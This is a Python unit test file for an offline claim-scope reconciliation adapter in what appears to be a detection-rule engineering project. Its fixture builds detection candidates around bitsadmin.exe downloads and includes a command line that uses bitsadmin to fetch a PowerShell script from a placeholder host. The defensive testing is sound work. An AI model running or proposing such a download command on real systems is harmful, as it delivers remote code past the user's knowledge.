"""Unit tests for Task 03I-D isolated offline claim-scope reconciliation adapter."""

from __future__ import annotations

import json

from backend.services.task03i_c_methodology import build_task03i_c_candidates
from backend.services.task03i_d_claim_scope_reconciliation import reconcile_claim_scope_offline
from scripts.run_task03_experiment import validate_and_resolve_task03_decision


def _make_bitsadmin_fixture():
    obs = [
        {
            "evidence_id": "obs-1",
            "logsource_category": "process_creation",
            "normalized_fields": {
                "Image": "C:\\Windows\\System32\\bitsadmin.exe",
                "CommandLine": "bitsadmin.exe /transfer myjob /Download https://example.com/a.ps1",
            },
        }
    ]
    refs = [
        {"evidence_id": "ref-1", "record_kind": "attack_procedure", "canonical_text": "bitsadmin transfer download"}
    ]
    gb = build_task03i_c_candidates(
        logsource_category="process_creation",
        detection_objective="Detect execution of bitsadmin.exe performing a remote download operation.",
        observed_records=obs,
        reference_records=refs,
    )
    img_cand = next(h for h in gb.behavioral_hypotheses if h.field == "Image" and "bitsadmin" in h.value.lower())
    dl_cand = next(h for h in gb.behavioral_hypotheses if h.field == "CommandLine" and h.value.lower() == "download")
    tr_cand = next(h for h in gb.behavioral_hypotheses if h.field == "CommandLine" and h.value.lower() == "transfer")
    alias_maps = {
        "candidate_alias_to_id": {
            "C01": dl_cand.candidate_id,
            "C02": tr_cand.candidate_id,
            "C03": img_cand.candidate_id,
        },
        "graph_alias_to_item": {},
    }
    ticket = {
        "case_id": "fixture_bitsadmin",
        "title": "BITSAdmin Download",
        "description": "Detect bitsadmin.exe downloading remote files via BITS jobs.",
        "logsource_category": "process_creation",
    }
    return ticket, gb, alias_maps


def test_positive_disjunctive_same_field_alternative_reconciles():
    ticket, gb, alias_maps = _make_bitsadmin_fixture()
    decision = {
        "abstain": False,
        "detection_objective": "Detect execution of bitsadmin.exe performing a remote download operation.",
        "incident_analysis_summary": "bitsadmin.exe downloads a remote file.",
        "predicate_groups": [["C03", "C01"], ["C03", "C02"]],
        "required_detection_claims": ["C03", "C01", "C02"],
        "rationale": "C03 anchors bitsadmin.exe; C01 and C02 are alternative download command-line indicators.",
        "reference_knowledge_utilization": "ref-1",
        "graph_evidence_used": False,
        "graph_evidence_aliases": [],
        "graph_evidence_utilization": "none",
        "contextual_notes": [],
        "limitations_or_abstention": "none",
    }
    prior = {
        "overall_status": "OBJECTIVE_CONSISTENCY_PENDING_REVIEW",
        "c0_accepted": True,
        "materialization_status": "MATERIALIZED",
        "errors": ["C01:PARTIAL_DNF_BRANCH_ONLY", "C02:PARTIAL_DNF_BRANCH_ONLY"],
    }
    res = reconcile_claim_scope_offline(
        ticket=ticket,
        gsel_bundle=gb,
        alias_maps=alias_maps,
        decision_content_str=json.dumps(decision),
        validate_and_resolve_fn=validate_and_resolve_task03_decision,
        prior_result=prior,
    )
    assert res["reconciled"] is True
    assert res["reconciliation_status"] == "OFFLINE_RECONCILIATION_ALIGNED"
    assert res["global_mandatory_claims"] == ["C03"]
    assert res["alternative_branch_local_claims"] == ["C01", "C02"]


def test_negative_global_flag_mandated_in_objective_retained_pending():
    ticket, gb, alias_maps = _make_bitsadmin_fixture()
    # Objective mandates /transfer (or a specific flag), while branch 0 omits it
    decision = {
        "abstain": False,
        "detection_objective": "Detect bitsadmin.exe using the -transfer flag.",
        "incident_analysis_summary": "bitsadmin.exe downloads a remote file.",
        "predicate_groups": [["C03", "C01"], ["C03", "C02"]],
        "required_detection_claims": ["C03", "C01", "C02"],
        "rationale": "Alternative branches.",
        "reference_knowledge_utilization": "ref-1",
        "graph_evidence_used": False,
        "graph_evidence_aliases": [],
        "graph_evidence_utilization": "none",
        "contextual_notes": [],
        "limitations_or_abstention": "none",
    }
    prior = {
        "overall_status": "OBJECTIVE_CONSISTENCY_PENDING_REVIEW",
        "c0_accepted": True,
        "materialization_status": "MATERIALIZED",
        "errors": ["C01:PARTIAL_DNF_BRANCH_ONLY", "C02:PARTIAL_DNF_BRANCH_ONLY"],
    }
    res = reconcile_claim_scope_offline(
        ticket=ticket,
        gsel_bundle=gb,
        alias_maps=alias_maps,
        decision_content_str=json.dumps(decision),
        validate_and_resolve_fn=validate_and_resolve_task03_decision,
        prior_result=prior,
    )
    assert res["reconciled"] is False
    assert res["reconciliation_status"] == "PENDING_REVIEW_RETAINED"
    assert res["reason"] == "OBJECTIVE_GLOBAL_MANDATE_VIOLATION"


def test_negative_non_branch_scope_error_or_c0_rejected_retained():
    ticket, gb, alias_maps = _make_bitsadmin_fixture()
    decision = {
        "abstain": False,
        "detection_objective": "Detect execution of bitsadmin.exe.",
        "incident_analysis_summary": "bitsadmin.exe",
        "predicate_groups": [["C03", "C01"]],
        "required_detection_claims": ["C03", "C01"],
        "rationale": "Single branch.",
        "reference_knowledge_utilization": "ref-1",
        "graph_evidence_used": False,
        "graph_evidence_aliases": [],
        "graph_evidence_utilization": "none",
        "contextual_notes": [],
        "limitations_or_abstention": "none",
    }
    res_omitted = reconcile_claim_scope_offline(
        ticket=ticket,
        gsel_bundle=gb,
        alias_maps=alias_maps,
        decision_content_str=json.dumps(decision),
        validate_and_resolve_fn=validate_and_resolve_task03_decision,
        prior_result={
            "overall_status": "OBJECTIVE_CONSISTENCY_PENDING_REVIEW",
            "c0_accepted": True,
            "materialization_status": "MATERIALIZED",
            "errors": ["-Exec"],
        },
    )
    assert res_omitted["reconciled"] is False
    assert res_omitted["reason"] == "NON_BRANCH_SCOPE_ERRORS_PRESENT"

    res_c0 = reconcile_claim_scope_offline(
        ticket=ticket,
        gsel_bundle=gb,
        alias_maps=alias_maps,
        decision_content_str=json.dumps(decision),
        validate_and_resolve_fn=validate_and_resolve_task03_decision,
        prior_result={
            "overall_status": "OBJECTIVE_CONSISTENCY_PENDING_REVIEW",
            "c0_accepted": False,
            "materialization_status": "MATERIALIZED",
            "errors": ["C01:PARTIAL_DNF_BRANCH_ONLY"],
        },
    )
    assert res_c0["reconciled"] is False
    assert res_c0["reason"] == "C0_NOT_ACCEPTED_OR_NOT_MATERIALIZED"
